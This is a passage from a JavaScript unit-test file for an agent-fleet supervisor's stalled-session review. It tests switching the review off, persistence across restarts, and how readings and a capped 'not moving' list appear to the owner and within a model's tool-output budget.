      try { seen.late = turn.submit(turn.candidates.map((candidate) => cannotTellRow(candidate.handle))); } catch (error) { seen.late = error; }
    }
  } });
  const stopped = await f.run();
  assert.ok(seen.keptDuringTheTurn > 0, "the reader kept readings of the conversations on disk");
  assert.equal(seen.stopped, "The stalled-session review was switched off.");
  assert.ok(seen.late instanceof Error);
  assert.match(seen.late.message, /The stalled-session review was switched off\. Nothing is stored\./);
  assert.deepEqual({ skipped: stopped.skipped, reason: stopped.reason, reviewed: stopped.reviewed, failed: stopped.failed }, { skipped: true, reason: "stall-review-off", reviewed: 0, failed: 0 });
  assert.deepEqual(f.sup.store.stallReviews(), {});
  assert.equal(f.sup.store.stallReviewFailure(paseoKey("a")), null, "being switched off is not the session's failure");
  assert.equal(f.sup.stallReviewer.openRun, null);
  assert.equal(kept(f), null, "the folder of kept conversation text is gone");
  assert.deepEqual(f.sideEffects(), { actions: 1, cards: 0, chatPosts: 0, chatNotices: 0, pushes: 0, sends: 0, requestsToAnotherComputer: 0 }, "the one action is the owner's own preference change");

  // Rows a turn handed in before the switch are dropped as well.
  const early = stalledFleet(t, [stalled("a")], { deps: {
    stallReviewTurn: async (turn) => {
      seen.early = turn.submit([cannotTellRow(turn.candidates[0].handle)]);
      early.sup.updatePreferences({ stallReview: "off" }, { by: "owner" });
    }
  } });
  const dropped = await early.run();
  assert.equal(seen.early.accepted, true);
  assert.deepEqual({ skipped: dropped.skipped, reviewed: dropped.reviewed }, { skipped: true, reviewed: 0 });
  assert.deepEqual(early.sup.store.stallReviews(), {});

  // Switched off between the reading and the turn: no model is asked.
  const between = stalledFleet(t, [stalled("a")], { deps: {
    buildStallEvidence: async (row, context) => {
      between.sup.updatePreferences({ stallReview: "off" }, { by: "owner" });
      return buildStallEvidence(row, context);
    }
  } });
  const notAsked = await between.run();
  assert.deepEqual({ skipped: notAsked.skipped, reason: notAsked.reason }, { skipped: true, reason: "stall-review-off" });
  assert.equal(between.calls.length, 0);
  assert.equal(between.sup.store.stallReviewRuns().turns, 0);
  assert.equal(kept(between), null);

  // Off by the operator's variable from the start, over data a run left
  // behind: the first scheduled run removes the folder. The readings stay
  // stored and hidden, so switching back on shows them without a new turn.
  const before = stalledFleet(t, [stalled("a")]);
  await before.run();
  assert.ok(kept(before) > 0);
  before.sup.stop();
  const env = { OPENAGI_SUPERVISOR_STALL_REVIEW: "off" };
  const off = stalledFleet(t, [], { dir: before.dir, paseoHome: before.paseoHome, deps: { env } });
  assert.deepEqual(await off.run(), { skipped: true, reason: "stall-review-off", offBy: "environment" });
  assert.equal(kept(off), null);
  assert.equal(off.rowOf("a").stallReview, undefined);
  delete env.OPENAGI_SUPERVISOR_STALL_REVIEW;
  assert.equal(off.rowOf("a").stallReview.verdict, "cannot_tell");
  assert.equal((await off.run()).reason, "nothing-to-review");
  assert.equal(off.calls.length, 0);
});

test("readings, failures and the day's turn count survive a restart, and the table is bounded", async (t) => {
  const first = stalledFleet(t, [stalled("a"), stalled("b", { daysAgo: 4 }), stalled("fails", { daysAgo: 5 })], { rows: (candidate) => (candidate.handle === first.handleOf("fails") ? null : { verdict: "needs_owner", need: "The owner has to choose the copy." }) });
  await first.run();
  const kept = first.reviewOf("a");
  first.sup.stop();

  const again = stalledFleet(t, [], { dir: first.dir, paseoHome: first.paseoHome, rows: (candidate) => (candidate.handle === again.handleOf("fails") ? null : {}) });
  assert.deepEqual(again.reviewOf("a"), kept);
  assert.equal(again.rowOf("a").stallReview.need, "The owner has to choose the copy.");
  assert.equal(again.sup.store.stallReviewFailure(paseoKey("fails")).count, 1);
  assert.equal(again.sup.store.stallReviewRuns().turns, 1);
  // Nothing changed while it was down: the restart costs no model call, and
  // the failed session is still waiting out its back-off.
  const idle = await again.run();
  assert.equal(idle.reason, "waiting-out-failures");
  assert.equal(again.calls.length, 0);

  // What is read back is only what this code wrote.
  const review = { ...kept };
  const table = normalizeStallReviews({
    good: review,
    "no-hash": { ...review, hash: "" },
    "unknown-verdict": { ...review, verdict: "stuck" },
    "too-long": { ...review, stands: "x".repeat(STALL_FIELD_MAX.stands + 1) },
    "claims-confirmed": { ...review, verdict: "finished", confirmed: true, record: null },
    "left-long-ago": { ...review, offListAt: ago(15 * DAY) }
  }, NOW);
  assert.deepEqual(Object.keys(table).sort(), ["claims-confirmed", "good"]);
  assert.equal(table["claims-confirmed"].confirmed, false, "confirmed is never read back without its record");
  const many = Object.fromEntries(Array.from({ length: STALL_REVIEWS_MAX + 20 }, (_, index) => [`k${index}`, { ...review, reviewedAt: iso(NOW - index * MIN), offListAt: index % 2 ? ago(DAY) : null }]));
  const bounded = normalizeStallReviews(many, NOW);
  assert.equal(Object.keys(bounded).length, STALL_REVIEWS_MAX);
  assert.ok(Object.values(bounded).filter((entry) => !entry.offListAt).length === (STALL_REVIEWS_MAX + 20) / 2, "readings of sessions still on the list are kept first");
});

test("a reading is not shown for a session that is running again or has left the list, and comes back unread when the session returns unchanged", async (t) => {
  const f = stalledFleet(t, [stalled("a"), stalled("b", { daysAgo: 4 })]);
  await f.run();
  const setRow = (id, patch) => {
    const snapshot = f.sup.store.snapshot;
    f.sup.store.recordSnapshot({ ...snapshot, threads: snapshot.threads.map((row) => (row.key === paseoKey(id) ? { ...row, ...patch } : row)) });
  };
  setRow("a", { state: "running" });
  assert.equal(f.rowOf("a").stallReview, undefined);
  assert.equal(f.rowOf("b").stallReview.verdict, "cannot_tell");
  // The next pass finds it off the list.
  f.clock.now += 10 * MIN;
  assert.equal((await f.run()).listed, 1);
  assert.ok(f.reviewOf("a").offListAt);
  setRow("a", { state: "idle-no-pr" });
  assert.equal(f.rowOf("a").stallReview, undefined, "not shown again before a pass has seen it back");
  f.clock.now += 10 * MIN;
  const back = await f.run();
  assert.equal(back.reason, "nothing-to-review", "the same evidence is not read a second time");
  assert.equal(f.reviewOf("a").offListAt, null);
  assert.equal(f.rowOf("a").stallReview.verdict, "cannot_tell");
  assert.equal(f.calls.length, 1);
});

// ---------- what the owner sees ----------

test("the session row and the thread detail carry the reading beside the fixed rule's own label, marked as the Supervisor's reading", async (t) => {
  const f = stalledFleet(t, [stalled("a", { row: { blockers: ["no PR"] } })], {
    rows: () => ({ verdict: "needs_owner", title: "Signup form copy", need: "The owner has to choose the copy: the agent asked \"Short or long?\"" })
  });
  assert.equal(f.rowOf("a").stallReview, undefined);
  await f.run();
  const row = f.rowOf("a");
  assert.deepEqual(row.stallReview, {
    source: STALL_READING_NOTE,
    verdict: "needs_owner",
    inWords: "Needs you",
    title: "Signup form copy",
    asked: cannotTellRow("x").asked,
    stands: cannotTellRow("x").stands,
    whyNotMoving: cannotTellRow("x").whyNotMoving,
    need: "The owner has to choose the copy: the agent asked \"Short or long?\"",
    reason: cannotTellRow("x").reason,
    missing: cannotTellRow("x").missing,
    line: "The owner has to choose the copy: the agent asked \"Short or long?\"",
    reviewedAt: iso(NOW)
  });
  // The old label is still there, unchanged.
  assert.equal(row.reason, "no PR");
  assert.deepEqual(row.blockers, ["no PR"]);
  assert.equal(row.state, "idle-no-pr");
  const detail = f.sup.threadDetail(paseoKey("a"));
  assert.deepEqual(detail.stallReview, row.stallReview);
  assert.equal(detail.reason, "no PR");
  // The tool that returns one thread returns the reading whole.
  const thread = fleetThread(f.sup, { key: paseoKey("a") }).thread;
  assert.deepEqual(thread.stallReview, row.stallReview);
  assert.equal(thread.reason, "no PR");
});

test("fleet_status carries a short 'not moving' list from every read session, needs-the-owner first, beyond its 60-row cap", async (t) => {
  // 70 quiet rows that outrank the stalled ones in the status list.
  const filler = Array.from({ length: 70 }, (_, index) => ({ key: `codex:filler-${index}`, kind: "codex", title: `filler ${index}`, state: "needs-human", reason: "asks a question", lastActivityAt: ago(index * MIN) }));
  const verdicts = {
    done: { verdict: "finished" },
    waits: { verdict: "needs_someone_else", need: "A reviewer other than the author has to approve the pull request." },
    yours: { verdict: "needs_owner", need: "The owner has to choose the copy." },
    unsure: {}
  };
  const f = stalledFleet(t, Object.keys(verdicts).map((id, index) => stalled(id, { daysAgo: 2 + index, row: { state: "done", watch: { group: "working" }, lastActivityAt: ago(30 * DAY) } })), {
    extraRows: filler, rows: (candidate) => verdicts[Object.keys(verdicts).find((id) => f.handleOf(id) === candidate.handle)]
  });
  await f.run();
  const status = fleetStatus(f.sup);
  assert.equal(status.threads.length, 60);
  assert.equal(status.threads.some((row) => row.stallReview), false, "none of the read sessions is among the 60 rows shown");
  const list = status.notMoving;
  assert.equal(list.source, STALL_READING_NOTE);
  assert.equal(list.total, 4);
  assert.deepEqual(list.byVerdict, { needs_owner: 1, needs_someone_else: 1, cannot_tell: 1, finished: 1 });
  assert.deepEqual(list.sessions.map((session) => session.verdict), ["needs_owner", "needs_someone_else", "cannot_tell", "finished"]);
  assert.deepEqual(list.sessions[0], {
    key: paseoKey("yours"), title: "Signup form fix", sessionTitle: "yours", verdict: "needs_owner", inWords: "Needs you",
    line: "The owner has to choose the copy.", reviewedAt: iso(NOW)
  });
  assert.equal(list.sessions[3].inWords, "Finished (not confirmed)");
  assert.equal(list.waitingForAReading, 0);

  // A row that is shown carries the reading in short, beside its own reason.
  const shown = fleetStatus(stalledFleet(t, [stalled("a")], { rows: () => verdicts.yours }).sup);
  assert.equal(shown.notMoving, undefined, "before any run there is no list");
  const one = stalledFleet(t, [stalled("a")], { rows: () => verdicts.yours });
  await one.run();
  const compact = fleetStatus(one.sup).threads.find((row) => row.key === paseoKey("a"));
  assert.equal(compact.stallReview, "Supervisor's reading: Needs you");
  assert.equal(compact.reason, "no PR");
  assert.deepEqual(fleetStatus(one.sup).preferences.stallReview, "agent");

  // The list is short: what does not fit is counted, never dropped silently.
  const rows = Array.from({ length: 45 }, (_, index) => ({ key: `k${index}`, title: `t${index}`, stallReview: stallReviewView({ verdict: index === 44 ? "needs_owner" : "cannot_tell", title: "Work", missing: "Something.", reviewedAt: iso(NOW - index * MIN) }) }));
  const capped = notMovingList(rows);
  assert.equal(capped.sessions.length, 10);
  assert.equal(capped.notShown, 35);
  assert.equal(capped.total, 45);
  assert.deepEqual(capped.byVerdict, { needs_owner: 1, cannot_tell: 44 }, "every read session is counted, shown or not");
  assert.equal(capped.sessions[0].key, "k44", "what needs the owner leads, however old its reading");
  assert.equal(notMovingList([]), null);
  assert.equal(notMovingList(rows, { review: { mode: "off" } }), null);
});

test("a model is given only the start of a tool result, so the 'not moving' list is early and short: before questions and cards, inside a budget, each line cut at a word with a mark, and a status row carries the verdict alone, marked", (t) => {
  // 157 read sessions whose fields are as long as a review may write.
  const long = (name) => `${"word ".repeat(Math.floor((STALL_FIELD_MAX[name] - 1) / 5)).trimEnd()}.`;
  const extraRows = Array.from({ length: 157 }, (_, index) => ({ key: paseoKey(`0199aa11-2b3c-7d4e-8f90-${String(index).padStart(12, "0")}`), kind: "paseo", title: `session ${index}`, state: "idle-no-pr", reason: "no PR", lastActivityAt: ago(DAY + index * MIN) }));
  const f = stalledFleet(t, [], { extraRows });
  const reading = (index) => storedStallReview({ ...cannotTellRow("S-0"), verdict: "needs_owner", title: long("title"), stands: long("stands"), need: long("need") }, { hash: `h${index}`, group: "main" }, NOW - index * MIN);
  f.sup.store.saveStallReviews(Object.fromEntries(extraRows.map((row, index) => [row.key, reading(index)])), { day: iso(NOW).slice(0, 10), turns: 1, lastRunAt: iso(NOW), listed: 157, waiting: 0 });
  const seenByAModel = (status, value) => {
    const json = JSON.stringify(status);
    const at = json.indexOf(JSON.stringify(value));
    return at >= 0 && at + JSON.stringify(value).length <= TOOL_OUTPUT_MAX_CHARS;
  };

  // As on the owner's machine: more than a hundred open cards and questions.
  const question = (index) => ({ id: `fq_${index}`, title: `Question ${index}: ${"which of the two ways should this go ".repeat(3)}?`, options: ["One", "Two"], threadKey: extraRows[index].key, createdAt: ago(HOUR), needsYou: true });
  const card = (index) => ({ id: `fq_${index}`, kind: "decision", headline: `Card ${index} ${"about a decision ".repeat(5)}`, recommendation: "Pick one. ".repeat(15), brief: { whatChanged: "It changed. ".repeat(20), decision: "Decide. ".repeat(50), context: "Context. ".repeat(30) }, threadKey: extraRows[index].key, needsYou: true });
  const state = f.sup.getState();
  const busy = fleetStatus({ getState: () => ({ ...state, questions: Array.from({ length: 114 }, (_, index) => question(index)), cards: Array.from({ length: 114 }, (_, index) => card(index)) }) });
  const list = busy.notMoving;
  assert.ok(Object.keys(busy).indexOf("notMoving") < Object.keys(busy).indexOf("questions"), "the list comes before the questions and the cards");
  assert.ok(seenByAModel(busy, list), "the whole list is inside what a model is given");
  assert.ok(JSON.stringify(list).length <= 5_000, `the list is ${JSON.stringify(list).length} characters`);
  assert.equal(list.total, 157);
  assert.deepEqual(list.byVerdict, { needs_owner: 157 });
  assert.ok(list.sessions.length >= 6 && list.sessions.length <= 10, `${list.sessions.length} entries`);
  assert.equal(list.notShown, 157 - list.sessions.length, "what does not fit is counted");
  for (const entry of list.sessions) {
    assert.deepEqual(Object.keys(entry), ["key", "title", "sessionTitle", "verdict", "inWords", "line", "reviewedAt"]);
    assert.ok(entry.title.length <= 100 && entry.line.length <= 200);
    assert.match(entry.line, /^(?:word )+word…$/, "cut between words, and marked as cut");
  }
  assert.match(list.rest, /fleet_thread/);
  // The reading is whole where one session is read.
  assert.equal(fleetThread(f.sup, { key: list.sessions[0].key }).thread.stallReview.need, long("need"));
  for (const row of busy.threads) assert.equal(row.stallReview, "Supervisor's reading: Needs you");

  // With few cards the rows of the thread list are still read: the list did
  // not push them out.
  const quiet = fleetStatus({ getState: () => ({ ...state, questions: [0, 1, 2].map(question), cards: [0, 1, 2].map(card) }) });
  assert.ok(seenByAModel(quiet, quiet.notMoving));
  const rowsSeen = quiet.threads.filter((row) => seenByAModel(quiet, row)).length;
  assert.ok(rowsSeen >= 25, `${rowsSeen} thread rows are inside what a model is given`);

  // A reading that changed since it was read says so in the short form too.
  assert.equal(compactStallReview(stallReviewView({ ...reading(0), changedAt: iso(NOW) })), "Supervisor's reading: Needs you; the evidence has changed since");
});

test("a row that is one provider session of a chat shows the chat's reading and is not listed a second time", () => {
  const view = stallReviewView({ verdict: "cannot_tell", title: "Work", missing: "Something.", reviewedAt: iso(NOW) }, { ofTheWholeChat: true });
  assert.equal(view.ofTheWholeChat, "This row is one provider session of a chat. The reading is of the whole chat.");
  const list = notMovingList([{ key: "chat", title: "chat", stallReview: stallReviewView({ verdict: "cannot_tell", title: "Work", missing: "Something.", reviewedAt: iso(NOW) }) }, { key: "part", title: "part", stallReview: view }]);
  assert.equal(list.total, 1);
  assert.deepEqual(list.sessions.map((session) => session.key), ["chat"]);
});
